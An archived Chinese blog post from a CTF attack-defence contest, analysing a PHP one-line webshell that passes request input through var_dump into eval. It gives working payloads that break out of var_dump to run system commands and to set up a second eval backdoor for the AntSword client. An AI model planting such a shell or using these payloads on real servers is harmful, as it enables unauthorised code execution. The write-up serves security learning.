---
title: 一个有趣的PHP一句话 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/insterest-shell
published_at: '2019-06-30'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- PHP
- shell
summary: 源代码是这样的。其实刚拿到这个shell的时候我挺蒙的，不知道该怎么去利用，然后分析了一下，发现其实也还简单，下面我们一起来看下。
license: 版权归原作者所有
content_hash: sha256:b8efa33163323ec541fefd857e16541fcad7b7d7b190f98d73846ee67398fe57
---

> **原文标题**：一个有趣的PHP一句话 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/insterest-shell>
> **发布日期**：2019-06-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# 一个有趣的PHP一句话

源代码是这样的。其实刚拿到这个shell的时候我挺蒙的，不知道该怎么去利用，然后分析了一下，发现其实也还简单，下面我们一起来看下。

Y4er2019年6月30日2 分钟阅读

[#PHP](/tags/PHP/)[#shell](/tags/shell/)

文章目录

[记录](#记录)

## 记录

在iscc线下赛awd中遇到了一个shell，挺有意思，记录一下。

源代码是这样的。其实刚拿到这个shell的时候我挺蒙的，不知道该怎么去利用，然后分析了一下，发现其实也还简单，下面我们一起来看下。

```php
<?php
show_source(__FILE__);
$a = @$_REQUEST['a'];
@eval("var_dump($$a);");
```

首先从请求中拿到`$a`参数，然后经过一次`var_dump`输出`$$a`的值，最后交给`eval`去执行。

那么显然`eval`的参数我们是可以控制的，关键的点就在于怎么去控制`var_dump`函数输出的内容。

我们先来看下var_dump函数的效果

```php
$a= 'phpinfo();';
var_dump($a);
浏览器输出
E:\code\php\1.php:8:string 'phpinfo();' (length=10)
```

可以看出来他会把变量的类型和变量的值都输出出来。

然后我们回头来看`$$`，在之前的文章中提到过，`$$`是存在变量覆盖的，那么我们可以通过`$$`来把`a`变量覆盖为我们想要的值。

![image.jpg](./images/01.webp)

可以看到，当我们post提交`a=a=1`是，`$a`的值被覆盖为1，此时`eval`执行的是`eval("var_dump($a=1);")`

那么我们继续构造payload，闭合`var_dump`来拼接我们自己的函数。

```http
post
a=a=1);system(whoami
```

![image.jpg](./images/02.webp)

利用成功！

那么怎么让蚁剑也能用这个shell呢？继续修改我们的payload

```http
post
a=a=1);eval($_POST[p]);//
```

然后蚁剑配置

![image.jpg](./images/03.webp)

密码是p。这样就能连上蚁剑了。

s1ye师傅提出了另一种思路`${}`。~~他个臭嗨又偷偷看我文章~~

![image.jpg](./images/04.webp)

[← 上一篇**搜书大师去启动屏广告小记**](/posts/seekbook-adblock/)

[下一篇 →**Awd Note**](/posts/awd-note/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月16日6 分钟阅读

## [Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE](/posts/trend-micro-mobile-security-rce/)

WFUser权限绕过+setcertificatesconfig文件上传+getWidgetPoolManager文件包含，很明显的组合拳。

[#CVE](/tags/CVE/)[#PHP](/tags/PHP/)[#getshell](/tags/getshell/)[#bypass](/tags/bypass/)[#upload](/tags/upload/)

[→](/posts/trend-micro-mobile-security-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年2月22日2 分钟阅读

## [CVE-2022-23131 Zabbix Web Frontend Bypassing the SAML SSO Authentication](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)

zabbix5.4的虚拟机 配置saml sso登录。文章进一步梳理环境搭建、漏洞分析、后利用等内容。

[#CVE](/tags/CVE/)[#zabbix](/tags/zabbix/)[#bypass](/tags/bypass/)[#PHP](/tags/PHP/)

[→](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年1月28日5 分钟阅读

## [CVE-2021-42631 PrinterLogic Web Stack unserialize RCE](/posts/cve-2021-42631-printerlogic-web-stack-unserialize-rce/)

前言 看到推特上有人发 PrinterLogic Web Stack unserialize RCE，但是poc打码了，所以自己下了一个分析一下。

[#RCE](/tags/RCE/)[#PHP](/tags/PHP/)[#unserialize](/tags/unserialize/)[#PrinterLogic](/tags/PrinterLogic/)

[→](/posts/cve-2021-42631-printerlogic-web-stack-unserialize-rce/)
